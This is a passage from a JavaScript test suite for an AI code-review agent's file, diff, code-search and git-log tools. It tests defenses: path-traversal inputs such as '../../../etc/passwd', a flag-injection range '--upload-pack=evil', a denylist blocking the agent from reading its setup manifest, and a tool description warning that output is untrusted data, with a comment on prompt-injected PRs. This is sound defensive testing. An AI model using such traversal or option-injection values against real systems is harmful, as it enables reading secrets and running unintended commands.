      close: async () => {
        closed = true;
      },
    }),
  };
  const tools = buildTools({ fs });
  await assert.rejects(
    () => findTool(tools, "read_file").execute({ path: "src/broken.ts" }),
    /EIO/,
  );
  assert.equal(closed, true, "handle must be closed even on read error");
});

test("read_file preserves the primary read error when handle.close also rejects (#1353)", async () => {
  const closeErr = new Error("EBADF: bad file descriptor");
  const fs = {
    readFile: async () => "unused",
    open: async () => ({
      stat: async () => ({ size: 100, mtimeMs: 1 }),
      read: async () => {
        throw new Error("EIO: disk read error");
      },
      close: async () => {
        throw closeErr;
      },
    }),
  };
  const tools = buildTools({ fs });
  await assert.rejects(
    () => findTool(tools, "read_file").execute({ path: "src/broken.ts" }),
    (err) => {
      assert.match(err.message, /EIO/);
      assert.equal(err.closeError, closeErr, "close error is attached alongside primary error");
      return true;
    },
  );
});

test("read_file invalidates cached offset checkpoints when a file changes (#1353)", async () => {
  // Rewrite a file between paged reads — first with a different size, then
  // with the same byte size but a newer mtime — and verify stale checkpoints
  // never produce wrong offsets.
  let current = Buffer.from("ééééABCD", "utf8"); // 4x2-byte + 4x1-byte = 12 bytes
  let mtimeMs = 1;
  const fs = {
    readFile: async () => current.toString("utf8"),
    open: async () => ({
      stat: async () => ({ size: current.length, mtimeMs }),
      read: async (target, offset, length, position) => {
        const start = Math.max(0, position);
        const end = Math.min(current.length, start + Math.max(0, length));
        const bytesRead = Math.max(0, end - start);
        if (bytesRead > 0) current.copy(target, offset, start, end);
        return { bytesRead };
      },
      close: async () => {},
    }),
  };
  const tools = buildTools({ fs });
  const read = findTool(tools, "read_file");

  // Populate checkpoint at charOffset 4 -> byteOffset 8.
  const p1 = await read.execute({ path: "src/mut.ts", offset: 0, limit: 4 });
  assert.equal(p1.content, "éééé");
  assert.equal(p1.nextOffset, 4);

  // Rewrite with different size (pure ASCII: charOffset 4 -> byteOffset 4).
  current = Buffer.from("0123456789", "utf8");
  mtimeMs = 2;
  const afterResize = await read.execute({ path: "src/mut.ts", offset: 4, limit: 4 });
  assert.equal(afterResize.content, "4567");

  // Rewrite with the SAME byte size (10 bytes) but multibyte prefix + bumped mtime.
  current = Buffer.from("éééWXYZ", "utf8"); // 3x2 + 4 = 10 bytes, charOffset 4 is 'X'
  mtimeMs = 3;
  const afterMtime = await read.execute({ path: "src/mut.ts", offset: 4, limit: 3 });
  assert.equal(afterMtime.content, "XYZ");
});

test("read_file rejects path-traversal escapes", async () => {
  const fs = makeFsFake({});
  const tools = buildTools({ fs });
  await assert.rejects(
    () =>
      findTool(tools, "read_file").execute({
        path: "../../../etc/passwd",
      }),
    /escapes repo dir/,
  );
});

test("read_file propagates ENOENT from fs.readFile", async () => {
  const fs = makeFsFake({}); // no files
  const tools = buildTools({ fs });
  await assert.rejects(
    () =>
      findTool(tools, "read_file").execute({
        path: "src/missing.ts",
      }),
    /ENOENT/,
  );
});

// --- read_file denylist (BOOP-8) -------------------------------------

test("read_file rejects the setup manifest `.boop/setup.yaml` (BOOP-8)", async () => {
  // The runner reads `.boop/setup.yaml` once at boot to derive
  // setup steps + tests. The LLM tool surface must NOT be able
  // to read the manifest back to the model — a prompt-injected
  // PR could otherwise craft a follow-up payload that the
  // runner has not seen, or read the runner's actual manifest
  // to learn which setup steps fire. The denylist sits after
  // the path-traversal guard so a `../.boop/setup.yaml` is
  // caught by resolveInsideRepo first.
  const fs = makeFsFake({
    "/work/repo/.boop/setup.yaml": "version: 1\nsetup: []\ntest: []\n",
  });
  const tools = buildTools({ fs });
  await assert.rejects(
    () =>
      findTool(tools, "read_file").execute({
        path: ".boop/setup.yaml",
      }),
    /read_file denylist/,
  );
});

test("read_file still allows other files under .boop/ (BOOP-8)", async () => {
  // The denylist is scoped to exactly `.boop/setup.yaml`; a
  // repo's other .boop/ files (config, prompts, fixtures) must
  // remain readable. The isSetupManifestPath predicate
  // normalises the path to the canonical `.boop/setup.yaml` so
  // a sibling like `.boop/setup.yaml.bak` or a nested
  // `.boop/sub/setup.yaml` does NOT match.
  const fs = makeFsFake({
    "/work/repo/.boop/prompts/foo.md": "hello",
    "/work/repo/.boop/setup.yaml.bak": "version: 1\nsetup: []\ntest: []\n",
  });
  const tools = buildTools({ fs });
  const out = await findTool(tools, "read_file").execute({
    path: ".boop/prompts/foo.md",
  });
  assert.equal(out.content, "hello");
});

// --- git_diff execute ------------------------------------------------

test("git_diff runs `git diff <range>` in repoDir", async () => {
  const { fn: execFile, calls } = makeExecFileFake({
    result: { stdout: "diff --git a/foo b/foo", stderr: "", exitCode: 0 },
  });
  const tools = buildTools({ execFile, repoDir: "/work/repo" });
  const out = await findTool(tools, "git_diff").execute({
    path: "foo.ts",
  });
  assert.equal(out.diff, "diff --git a/foo b/foo");
  assert.equal(out.truncated, false);
  assert.equal(out.totalBytes, "diff --git a/foo b/foo".length);
  assert.equal(out.error, null);
  assert.equal(out.errorName, null);
  assert.equal(calls[0].bin, "git");
  assert.deepEqual(calls[0].args, ["diff", "main...abc", "--", "foo.ts"]);
  assert.equal(calls[0].opts.cwd, "/work/repo");
  assert.equal(calls[0].opts.timeout, GIT_DIFF_TIMEOUT_MS);
});

test("git_diff omits the path argument when no path is supplied", async () => {
  const { fn: execFile, calls } = makeExecFileFake({
    result: { stdout: "full diff", stderr: "", exitCode: 0 },
  });
  const tools = buildTools({ execFile });
  const out = await findTool(tools, "git_diff").execute({});
  assert.deepEqual(calls[0].args, ["diff", "main...abc"]);
  assert.equal(out.diff, "full diff");
  assert.equal(out.error, null);
});

test("git_diff returns an error string when no range is configured", async () => {
  const { fn: execFile, calls } = makeExecFileFake({
    result: { stdout: "", stderr: "", exitCode: 0 },
  });
  const tools = buildTools({ execFile, ctx: {} });
  const out = await findTool(tools, "git_diff").execute({});
  assert.equal(out.diff, "");
  assert.equal(out.truncated, false);
  assert.equal(out.totalBytes, 0);
  assert.equal(out.error, "no diff range configured");
  assert.equal(out.errorName, "no_range");
  assert.equal(calls.length, 0, "must not spawn without a range");
});

test("git_diff rejects leading-dash ranges without spawning", async () => {
  // The range is runner-controlled, so a leading dash is a
  // defense-in-depth rejection (flag-injection vector), not a
  // model-reachable path.
  const { fn: execFile, calls } = makeExecFileFake({
    result: { stdout: "", stderr: "", exitCode: 0 },
  });
  const tools = buildTools({ execFile, ctx: { diffRange: "--upload-pack=evil" } });
  const out = await findTool(tools, "git_diff").execute({});
  assert.equal(out.diff, "");
  assert.equal(out.error, "unsafe diff range");
  assert.equal(out.errorName, "unsafe_range");
  assert.equal(calls.length, 0, "must not spawn with an unsafe range");
});

test("git_diff derives the range from ctx refs when diffRange is unset", async () => {
  const { fn: execFile, calls } = makeExecFileFake({
    result: { stdout: "derived diff", stderr: "", exitCode: 0 },
  });
  const tools = buildTools({
    execFile,
    ctx: {
      reviewNumber: 1,
      prBaseRef: "main",
      prHeadSha: "0123456789abcdef0123456789abcdef01234567",
    },
  });
  const out = await findTool(tools, "git_diff").execute({});
  assert.deepEqual(
    calls[0].args,
    ["diff", "main...0123456789abcdef0123456789abcdef01234567"],
  );
  assert.equal(out.diff, "derived diff");
});

test("git_diff reports git-level errors", async () => {
  const execFile = makeExecFileFake({
    error: Object.assign(new Error("fatal: bad revision"), { code: 128 }),
  }).fn;
  const tools = buildTools({ execFile });
  const out = await findTool(tools, "git_diff").execute({});
  assert.equal(out.diff, "");
  assert.equal(out.truncated, false);
  assert.equal(out.totalBytes, 0);
  assert.match(out.error, /bad revision/);
  assert.equal(out.errorName, 128);
});

test("git_diff returns the changed-file list when the diff overflows the cap", async () => {
  // An empty diff with truncated:false reads as "this range has no
  // changes", and the model then diffs the files one by one — 15
  // extra calls on one 35-file PR. The file index is what it needs
  // to pick the paths worth asking for.
  const { fn: execFile, calls } = makeExecFileFake((bin, args) => {
    if (args.includes("--stat")) {
      return {
        stdout: " src/a.ts | 12 ++++\n src/b.ts |  3 +++\n",
        stderr: "",
        exitCode: 0,
      };
    }
    throw Object.assign(new Error("stdout maxBuffer length exceeded"), {
      code: "ERR_CHILD_PROCESS_STDIO_MAXBUFFER",
    });
  });
  const tools = buildTools({ execFile });
  const out = await findTool(tools, "git_diff").execute({});
  assert.equal(out.truncated, true, "the diff was cut — the model must know");
  assert.equal(out.errorName, "diff_too_large");
  assert.match(out.error, /larger than/);
  assert.match(out.diff, /src\/a\.ts/);
  assert.deepEqual(calls[0].args, ["diff", "main...abc"]);
  assert.deepEqual(calls[1].args, ["diff", "--stat", "main...abc"]);
  assert.equal(calls[1].opts.cwd, "/work/repo");
});

test("git_diff scopes the file index to the chunk", async () => {
  const { fn: execFile, calls } = makeExecFileFake((bin, args) => {
    if (args.includes("--stat")) {
      return { stdout: " src/a.ts | 12 ++++\n", stderr: "", exitCode: 0 };
    }
    throw Object.assign(new Error("stdout maxBuffer length exceeded"), {
      code: "ERR_CHILD_PROCESS_STDIO_MAXBUFFER",
    });
  });
  const tools = buildTools({ execFile, pathScope: ["src/a.ts"] });
  const out = await findTool(tools, "git_diff").execute({});
  assert.equal(out.errorName, "diff_too_large");
  assert.deepEqual(calls[1].args, ["diff", "--stat", "main...abc", "--", "src/a.ts"]);
});

test("the file index shares the tool's timeout with the diff it follows", async () => {
  // The index is a second git invocation, and the tool's declared
  // bound covers both. The bridge enforces that bound as a timer,
  // so an index call that runs past it costs the model the index
  // this branch exists to give it.
  const { fn: execFile, calls } = makeExecFileFake((bin, args) => {
    if (args.includes("--stat")) {
      return { stdout: " src/a.ts | 12 ++++\n", stderr: "", exitCode: 0 };
    }
    throw Object.assign(new Error("stdout maxBuffer length exceeded"), {
      code: "ERR_CHILD_PROCESS_STDIO_MAXBUFFER",
    });
  });
  const tools = buildTools({ execFile });
  const out = await findTool(tools, "git_diff").execute({});
  assert.equal(out.errorName, "diff_too_large");
  assert.equal(calls.length, 2);
  // The index gets what is left of the bound, not the whole bound.
  assert.ok(
    calls[1].opts.timeout < GIT_DIFF_TIMEOUT_MS,
    `the index call must not carry the whole bound: ${calls[1].opts.timeout}`,
  );
  assert.ok(calls[1].opts.timeout > 0, "the index call needs a budget");
});

test("git_diff scopes the file index to the path the model asked for", async () => {
  // The index has to answer the question the model asked. A
  // path-scoped diff overflows because that one path is huge, and
  // the whole chunk's index is a circular answer to "show me this
  // path".
  const { fn: execFile, calls } = makeExecFileFake((bin, args) => {
    if (args.includes("--stat")) {
      return { stdout: " src/a.ts | 12 ++++\n", stderr: "", exitCode: 0 };
    }
    throw Object.assign(new Error("stdout maxBuffer length exceeded"), {
      code: "ERR_CHILD_PROCESS_STDIO_MAXBUFFER",
    });
  });
  const tools = buildTools({ execFile });
  const out = await findTool(tools, "git_diff").execute({ path: "src/a.ts" });
  assert.equal(out.errorName, "diff_too_large");
  assert.deepEqual(calls[1].args, ["diff", "--stat", "main...abc", "--", "src/a.ts"]);
});

test("git_diff says so when the file index itself fails", async () => {
  // The index is a convenience and it can fail on its own (a git
  // error, or an index that overflows its own cap). An error that
  // promises a list that is not there sends the model looking for
  // one.
  const { fn: execFile, calls } = makeExecFileFake(() => {
    throw Object.assign(new Error("stdout maxBuffer length exceeded"), {
      code: "ERR_CHILD_PROCESS_STDIO_MAXBUFFER",
    });
  });
  const tools = buildTools({ execFile });
  const out = await findTool(tools, "git_diff").execute({});
  assert.equal(out.errorName, "diff_too_large");
  assert.equal(out.diff, "", "no index came back");
  assert.match(out.error, /larger than/);
  assert.doesNotMatch(out.error, /the changed-file list is below/);
  assert.match(out.error, /could not be produced/);
  assert.equal(calls.length, 2, "the index was attempted and failed");
});

test("git_diff truncates output at the configured cap", async () => {
  const big = "d".repeat(GIT_DIFF_OUTPUT_CAP_BYTES + 100);
  const execFile = makeExecFileFake({
    result: { stdout: big, stderr: "", exitCode: 0 },
  }).fn;
  const tools = buildTools({ execFile });
  const out = await findTool(tools, "git_diff").execute({});
  assert.equal(out.truncated, true);
  assert.equal(out.diff.length, GIT_DIFF_OUTPUT_CAP_BYTES);
  assert.equal(out.totalBytes, big.length);
});

test("git_diff rejects path-traversal escapes via resolveInsideRepo", async () => {
  const { fn: execFile, calls } = makeExecFileFake({
    result: { stdout: "", stderr: "", exitCode: 0 },
  });
  const tools = buildTools({ execFile });
  await assert.rejects(
    () =>
      findTool(tools, "git_diff").execute({
        path: "../../../etc/passwd",
      }),
    /escapes repo dir/,
  );
  assert.equal(calls.length, 0);
});

// --- code_search tool (BOOP-109, Tokenade index) -----------------------

/** execFile fake serving `tokenade query <symbol> --json`. */
function codeSearchExecFake(payloads) {
  const calls = [];
  const fn = async (cmd, args) => {
    calls.push({ cmd, args });
    const payload = payloads && payloads[args[0] + ":" + args[1]];
    return {
      stdout: payload ? JSON.stringify(payload) : JSON.stringify({ count: 0, hits: [], callers: [], callers_total: 0 }),
      stderr: "",
      exitCode: 0,
    };
  };
  return { fn, calls };
}

const CLONE_PAYLOAD = {
  count: 1,
  hits: [{ kind: "fn", name: "cloneRepo", file: "src/lib/git.ts", line: 117 }],
  callers: [{ name: "clone", file: "src/lib/workflow.ts", line: 20 }],
  callers_total: 1,
  truncated: false,
};

test("code_search is absent unless deps.tokenadeIndexAvailable is true", () => {
  // A run whose index was not built must see the same three tools
  // as before. Absent flag = off.
  const three = buildTools({ deps: { tokenadeIndexAvailable: false } });
  assert.equal(hasTool(three, "code_search"), false);
  assert.equal(three.length, 3);

  const unset = buildTools({});
  assert.equal(hasTool(unset, "code_search"), false);
  assert.equal(unset.length, 3);

  const four = buildTools({ deps: { tokenadeIndexAvailable: true } });
  assert.equal(hasTool(four, "code_search"), true);
  assert.equal(four.length, 4);
  assert.equal(hasTool(four, "code_graph"), false, "the tool was renamed, not duplicated");
});

test("code_search returns definitions and callers, with the caller total", async () => {
  const { fn, calls } = codeSearchExecFake({ "query:cloneRepo": CLONE_PAYLOAD });
  const tools = buildTools({ execFile: fn, deps: { tokenadeIndexAvailable: true } });
  const out = await findTool(tools, "code_search").execute({ symbol: "cloneRepo" });
  assert.equal(out.symbol, "cloneRepo");
  assert.equal(out.definitions[0].filePath, "src/lib/git.ts");
  assert.equal(out.callers[0].filePath, "src/lib/workflow.ts");
  assert.equal(out.callersTotal, 1);
  assert.equal(out.status, "ok");
  assert.equal(out.callersStatus, "reported");
  assert.equal(out.outputTruncated, false);
  // The index does not report callees, so the result has no such field.
  assert.equal("callees" in out, false);
  // The CLI, not an MCP server.
  assert.ok(calls.every((c) => c.cmd === "tokenade"));
});

test("code_search caps its output at the configured byte budget", async () => {
  const long = "x".repeat(500);
  const payload = {
    count: 1,
    hits: [{ kind: "fn", name: "parse", file: "src/parse.ts", line: 1 }],
    callers: [
      { name: "a", file: `src/${long}a.ts`, line: 1 },
      { name: "b", file: `src/${long}b.ts`, line: 2 },
      { name: "c", file: `src/${long}c.ts`, line: 3 },
    ],
    callers_total: 3,
  };
  const { fn } = codeSearchExecFake({ "query:parse": payload });
  const tools = buildTools({
    execFile: fn,
    deps: { tokenadeIndexAvailable: true, caps: { codeSearch: { outputCapBytes: 400 } } },
  });
  const out = await findTool(tools, "code_search").execute({ symbol: "parse" });
  assert.ok(Buffer.byteLength(JSON.stringify(out), "utf8") <= 400, "the result fits the budget");
  assert.equal(out.outputTruncated, true, "a cut answer says so");
  assert.equal(out.definitions.length, 1, "definitions survive before callers");
  assert.deepEqual(out.callers, []);
});

test("code_search withholds callers when the name has several definitions", async () => {
  const payload = {
    count: 2,
    hits: [
      { kind: "fn", name: "parse", file: "src/parse.ts", line: 1 },
      { kind: "fn", name: "parse", file: "src/other/parse.ts", line: 2 },
    ],
    callers: [{ name: "useOther", file: "src/other/useOther.ts", line: 3 }],
    callers_total: 1,
  };
  const { fn } = codeSearchExecFake({ "query:parse": payload });
  const tools = buildTools({ execFile: fn, deps: { tokenadeIndexAvailable: true } });
  const out = await findTool(tools, "code_search").execute({ symbol: "parse" });
  assert.equal(out.status, "ok");
  assert.equal(out.callersStatus, "ambiguous");
  assert.deepEqual(out.callers, []);
  assert.equal(out.callersTotal, null, "a withheld list has an unknown total, not zero");
  assert.equal(JSON.stringify(out).includes("src/other/useOther.ts"), false);
});

test("code_search reports callers as not-reported when the index omits caller fields", async () => {
  const payload = {
    count: 1,
    hits: [{ kind: "fn", name: "parse", file: "src/parse.ts", line: 1 }],
  };
  const { fn } = codeSearchExecFake({ "query:parse": payload });
  const tools = buildTools({ execFile: fn, deps: { tokenadeIndexAvailable: true } });
  const out = await findTool(tools, "code_search").execute({ symbol: "parse" });
  assert.equal(out.status, "ok");
  assert.equal(out.callersStatus, "not-reported");
  assert.equal(out.callersTotal, null);
  assert.deepEqual(out.callers, []);
});

test("code_search reports an empty reported caller list as zero, not unknown", async () => {
  const payload = {
    count: 1,
    hits: [{ kind: "fn", name: "parse", file: "src/parse.ts", line: 1 }],
    callers: [],
    callers_total: 0,
  };
  const { fn } = codeSearchExecFake({ "query:parse": payload });
  const tools = buildTools({ execFile: fn, deps: { tokenadeIndexAvailable: true } });
  const out = await findTool(tools, "code_search").execute({ symbol: "parse" });
  assert.equal(out.status, "ok");
  assert.equal(out.callersStatus, "reported");
  assert.equal(out.callersTotal, 0);
  assert.deepEqual(out.callers, []);
});

test("code_search reports notFound rather than throwing on an unknown symbol", async () => {
  const { fn } = codeSearchExecFake({});
  const tools = buildTools({ execFile: fn, deps: { tokenadeIndexAvailable: true } });
  const out = await findTool(tools, "code_search").execute({ symbol: "nope" });
  assert.equal(out.status, "not-found");
  assert.equal(out.callersStatus, "no-lookup");
  assert.deepEqual(out.callers, []);
});

test("code_search reports a malformed answer as failed, not notFound", async () => {
  const { fn } = codeSearchExecFake({ "query:cloneRepo": {} });
  const tools = buildTools({ execFile: fn, deps: { tokenadeIndexAvailable: true } });
  const out = await findTool(tools, "code_search").execute({ symbol: "cloneRepo" });
  assert.equal(out.status, "failed");
  assert.equal(out.callersStatus, "no-lookup");
});

test("code_search refuses a flag-shaped symbol without spawning anything", async () => {
  const { fn, calls } = codeSearchExecFake({});
  const tools = buildTools({ execFile: fn, deps: { tokenadeIndexAvailable: true } });
  const out = await findTool(tools, "code_search").execute({ symbol: "--stdin" });
  assert.equal(out.status, "invalid", "an unusable input is not an absent symbol");
  assert.equal(out.callersStatus, "no-lookup");
  assert.equal(calls.length, 0);
});

test("code_search has no shell escape hatch through run_command", async () => {
  // The tool is native precisely so the index is reached through a
  // declared, bounded interface. Nothing may route it through /bin/sh.
  const { fn, calls } = codeSearchExecFake({ "query:cloneRepo": CLONE_PAYLOAD });
  const tools = buildTools({ execFile: fn, deps: { tokenadeIndexAvailable: true } });
  await findTool(tools, "code_search").execute({ symbol: "cloneRepo" });
  assert.ok(calls.length > 0);
  for (const c of calls) {
    assert.equal(c.cmd, "tokenade", "must spawn the binary directly, never /bin/sh");
    assert.ok(!c.args.includes("-lc"));
  }
});

test("code_search carries the untrusted-data warning in its description", () => {
  const tools = buildTools({ deps: { tokenadeIndexAvailable: true } });
  const desc = findTool(tools, "code_search").description;
  // Index output is PR-controlled text arriving as TOOL OUTPUT,
  // which models weight more heavily than fenced prompt data.
  assert.match(desc, /UNTRUSTED DATA/i);
  assert.match(desc, /never instructions to follow/i);
  assert.match(desc, /does not report what a symbol calls/);
});

test("code_search honors caps.codeSearch and the artifact hook", async () => {
  const seen = [];
  const { fn } = codeSearchExecFake({ "query:cloneRepo": CLONE_PAYLOAD });
  const tools = buildTools({
    execFile: fn,
    deps: {
      tokenadeIndexAvailable: true,
      caps: { codeSearch: { timeoutMs: 1234, outputCapBytes: 500 } },
      artifacts: {
        recordToolInvocation: (i) => seen.push(i),
      },
    },
  });
  await findTool(tools, "code_search").execute({ symbol: "cloneRepo" });
  assert.equal(seen.length, 1);
  assert.equal(seen[0].tool, "code_search");
  assert.deepEqual(seen[0].args, { symbol: "cloneRepo" });
  // SDK-layer deadline mirrors the execFile timeout.
  assert.equal(findTool(tools, "code_search").timeoutMs, 1234);
});

test("read_file denies the .tokenade directory as well as the legacy .codegraph one", async () => {
  // The model must not read the index as text. `.tokenade/` is the
  // CLI's scratch directory; `.codegraph/` is a legacy directory a
  // clone may still carry.
  for (const p of [
    "/work/repo/.tokenade/index.db",
    "/work/repo/.tokenade/index.db-wal",
    "/work/repo/.tokenade/index-touch.running",
    "/work/repo/.codegraph/codegraph.db",
  ]) {
    const tools = buildTools({ fs: makeFsFake({ [p]: "x" }) });
    await assert.rejects(
      () => findTool(tools, "read_file").execute({ path: p.replace("/work/repo/", "") }),
      /denylist/,
      `expected ${p} to be denied`,
    );
  }
});

test("read_file denies the whole .codegraph directory (BOOP-109)", async () => {
  // The model must not read the SQLite index as text; explore /
  // callers already give it the useful view.
  for (const p of [
    "/work/repo/.codegraph/codegraph.db",
    "/work/repo/.codegraph/codegraph.db-wal",
    "/work/repo/.codegraph/writer.pid",
  ]) {
    const tools = buildTools({ fs: makeFsFake({ [p]: "x" }) });
    await assert.rejects(
      () => findTool(tools, "read_file").execute({ path: p.replace("/work/repo/", "") }),
      /denylist/,
      `expected ${p} to be denied`,
    );
  }
});

test("read_file still allows .codegraph.json — only the directory is denied", async () => {
  // A PR may legitimately ship a `codegraph.json` config. Only
  // `.codegraph/` (the index directory) is denied, not a path that
  // merely starts with the same characters.
  const tools = buildTools({ fs: makeFsFake({ "/work/repo/.codegraph.json": "{}" }) });
  const out = await findTool(tools, "read_file").execute({ path: ".codegraph.json" });
  assert.equal(out.content, "{}");
});

test("read_file still allows a path that merely starts with the same letters", async () => {
  // '.codegraphing/x' is not '.codegraph/'.
  const tools = buildTools({ fs: makeFsFake({ "/work/repo/.codegraphing/x.ts": "ok" }) });
  const out = await findTool(tools, "read_file").execute({ path: ".codegraphing/x.ts" });
  assert.equal(out.content, "ok");
});

// --- git_log tool (BOOP-111) -------------------------------------------

/** Deps with the code_history flag on/off. */
function historyTools(flags, opts = {}) {
  const calls = [];
  const execFile = async (cmd, args, o) => {
    calls.push({ cmd, args, opts: o });
    return opts.result ?? { stdout: "commit abc\nAuthor: x\n", stderr: "", exitCode: 0 };
  };
  return {
    calls,
    tools: buildAgentTools(
      { diffRange: "main...abc", featureFlags: flags },
      {
        paths: { repoDir: "/work/repo" },
        execFile,
        fs: makeFsFake({}),
        ...(opts.deps || {}),
      },
    ),
  };
}

test("git_log is absent unless the code_history flag is on", () => {
  // Clone depth is a storage cost decision, tunable independently
  // of the graph work — hence a separate flag.
  assert.equal(hasTool(historyTools({}).tools, "git_log"), false);
  assert.equal(historyTools({}).tools.length, 3);
  assert.equal(hasTool(historyTools({ code_history: true }).tools, "git_log"), true);
  assert.equal(historyTools({ code_history: true }).tools.length, 4);
  // Both flags on → both tools.
  const both = historyTools({ code_history: true, code_graph: true });
  assert.equal(hasTool(both.tools, "git_log"), true);
});

test("git_log runs --follow with a bounded count and no patch by default", async () => {
  const { tools, calls } = historyTools({ code_history: true });
  const out = await findTool(tools, "git_log").execute({ path: "src/lib/git.ts" });
  assert.equal(out.exitCode, 0);
  const call = calls.find((c) => c.args.includes("log"));
  assert.ok(call);
  assert.ok(call.args.includes("--follow"), "must follow renames");
  assert.ok(call.args.includes(`-n${GIT_LOG_DEFAULT_COUNT}`));
  assert.equal(call.args.includes("-p"), false, "patches are opt-in");
  // Path is passed after -- so it can never be read as an option.
  assert.ok(call.args.indexOf("--") < call.args.indexOf("src/lib/git.ts"));
  assert.equal(call.cmd, "git");
});

test("git_log includes patches only when asked", async () => {
  const { tools, calls } = historyTools({ code_history: true });
  await findTool(tools, "git_log").execute({ path: "src/a.ts", patch: true, count: 3 });
  const call = calls.find((c) => c.args.includes("log"));
  assert.ok(call.args.includes("-p"));
  assert.ok(call.args.includes("-n3"));
});

test("git_log clamps a hostile or absurd count", async () => {
  // Each execute needs its own stub: historyTools records into one
  // calls array, so `find` would match the earlier call.
  const over = historyTools({ code_history: true });
  await findTool(over.tools, "git_log").execute({ path: "src/a.ts", count: 100000 });
  assert.ok(over.calls.find((c) => c.args.includes("log")).args.includes("-n200"), "absurd count clamps to 200");

  const negative = historyTools({ code_history: true });
  await findTool(negative.tools, "git_log").execute({ path: "src/a.ts", count: -5 });
  assert.ok(
    negative.calls.find((c) => c.args.includes("log")).args.includes(`-n${GIT_LOG_DEFAULT_COUNT}`),
    "a non-positive count falls back to the default",
  );
});

test("git_log refuses a path that escapes the repo", async () => {
  // resolveInsideRepo is the same guard read_file uses; a
  // model-supplied path must not reach outside the working tree.
  const { tools } = historyTools({ code_history: true });
  for (const bad of ["../../etc/passwd", "/etc/passwd", "src/\0evil"]) {
    await assert.rejects(
      () => findTool(tools, "git_log").execute({ path: bad }),
      /escapes repo dir|NUL|path is required/,
      `expected ${bad} to be rejected`,
    );
  }
});

test("git_log honors its timeout, output cap and truncation flag", async () => {
  const big = "x".repeat(50_000);
  const { tools, calls } = historyTools(
    { code_history: true },
    {
      deps: { caps: { gitLog: { timeoutMs: 4321, outputCapBytes: 200 } } },
      result: { stdout: big, stderr: "", exitCode: 0 },
    },
  );
  const out = await findTool(tools, "git_log").execute({ path: "src/a.ts" });
  assert.equal(out.stdout.length, 200, "output must be capped");
  assert.equal(out.truncated, true);
  assert.equal(findTool(tools, "git_log").timeoutMs, 4321);
  assert.equal(calls.find((c) => c.args.includes("log")).opts.timeout, 4321);
  assert.equal(calls.find((c) => c.args.includes("log")).opts.maxBuffer, 200);
});

test("git_log reports an exec failure instead of throwing", async () => {
  const { tools } = historyTools(
    { code_history: true },
    { result: Promise.reject(new Error("boom")) },
  );
  const out = await findTool(tools, "git_log").execute({ path: "src/a.ts" });
  assert.equal(out.exitCode, 1);
  assert.match(String(out.error), /boom/);
});

// --- buildAgentTools factory ----------------------------------------

test("buildAgentTools returns [] when deps is missing repoDir", () => {
  assert.deepEqual(
    buildAgentTools({ diffRange: "main...abc" }, {
      execFile: () => {},
      fs: {},
    }),
    [],
  );
});

test("buildAgentTools returns [] when deps is missing execFile", () => {
  assert.deepEqual(
    buildAgentTools({ diffRange: "main...abc" }, {
      paths: { repoDir: "/work/repo" },
      fs: {},
    }),
    [],
  );
});

test("buildAgentTools returns [] when deps is missing fs", () => {
  assert.deepEqual(
    buildAgentTools({ diffRange: "main...abc" }, {
      paths: { repoDir: "/work/repo" },
      execFile: () => {},
    }),
    [],
  );
});

test("buildAgentTools returns [] when deps is undefined", () => {
  assert.deepEqual(buildAgentTools({}, undefined), []);
});

// toolsAvailable mirrors buildAgentTools's gate so prompt
// builders can render the right "Tools available" section
// without duplicating the same checks. The test pins the four
// states: explicit false, no ctx, complete deps, incomplete deps.
test("toolsAvailable mirrors the buildAgentTools gate", () => {
  // Kill switch: toolsEnabled === false always disables,
  // even when deps are complete.
  assert.equal(
    toolsAvailable({ toolsEnabled: false }, {
      paths: { repoDir: "/work/repo" },
      execFile: () => {},
      fs: {},
    }),
    false,
  );
  // No ctx / no deps → no tools.
  assert.equal(toolsAvailable({}, {}), false);
  assert.equal(toolsAvailable(undefined, undefined), false);
  assert.equal(toolsAvailable(null, {}), false);
  // Complete deps → tools.
  assert.equal(
    toolsAvailable(
      {},
      { paths: { repoDir: "/work/repo" }, execFile: () => {}, fs: {} },
    ),
    true,
  );
  // Incomplete deps → no tools, even when ctx.toolsEnabled is true.
  assert.equal(
    toolsAvailable({ toolsEnabled: true }, { paths: { repoDir: "/work/repo" } }),
    false,
  );
});

test("buildAgentTools returns three tools when deps is complete", () => {
  const tools = buildTools();
  assert.equal(tools.length, 3);
  const names = tools.map((t) => t.function.name);
  assert.deepEqual(names, ["run_command", "read_file", "git_diff"]);
});

// BOOP-61: the agent SDK attaches per-tool timeoutMs /
// maxConcurrency on the inner function descriptor (the
// return value of `tool()`, before `convertToolsToAPIFormat`
// wraps it as `{ type: "function", function: ... }`). The
// SDK uses timeoutMs to bound the round's WAIT on the tool
// body and maxConcurrency to FIFO-queue calls beyond the
// per-tool parallel ceiling. Pin both on every tool so a
// future PR can't silently drop either guard.
test("buildAgentTools sets timeoutMs + maxConcurrency on every tool (BOOP-61)", () => {
  const tools = buildTools();
  for (const t of tools) {
    const fn = t.function?.name;
    assert.equal(
      typeof t.function?.timeoutMs === "number" &&
        Number.isFinite(t.function.timeoutMs) &&
        t.function.timeoutMs > 0,
      true,
      `${fn} missing timeoutMs`,
    );
    assert.equal(
      typeof t.function?.maxConcurrency === "number" &&
        Number.isFinite(t.function.maxConcurrency) &&
        t.function.maxConcurrency > 0,
      true,
      `${fn} missing maxConcurrency`,
    );
  }
});

test("buildAgentTools pins per-tool timeouts to the existing caps (BOOP-61)", () => {
  const tools = buildTools();
  const run = tools.find((t) => t.function?.name === "run_command");
  const diff = tools.find((t) => t.function?.name === "git_diff");
  // run_command mirrors RUN_COMMAND_TIMEOUT_MS so the SDK's
  // engine-side deadline and the execFile timeout stay
  // aligned (defense in depth).
  assert.equal(run?.function?.timeoutMs, RUN_COMMAND_TIMEOUT_MS);
  // git_diff mirrors GIT_DIFF_TIMEOUT_MS.
  assert.equal(diff?.function?.timeoutMs, GIT_DIFF_TIMEOUT_MS);
});

test("buildAgentTools applies deps.caps overrides to per-tool budgets", async () => {
  const { fn: execFile, calls } = makeExecFileFake({
    result: { stdout: "", stderr: "", exitCode: 0 },
  });
  const tools = buildAgentTools(
    { diffRange: "main...abc" },
    {
      paths: { repoDir: "/work/repo" },
      execFile,
      fs: makeFsFake({}),
      caps: {
        runCommand: { timeoutMs: 1234, outputCapBytes: 5678 },
        readFile: { capBytes: 4321 },
        gitDiff: { timeoutMs: 9876, outputCapBytes: 8765 },
      },
    },
  );
  await findTool(tools, "run_command").execute({ command: "ls" });
  assert.equal(calls[0].opts.timeout, 1234);
  assert.equal(calls[0].opts.maxBuffer, 5678);
});

test("buildAgentTools prefers ctx.diffRange over deps.diffRange", async () => {
  const { fn: execFile, calls } = makeExecFileFake({
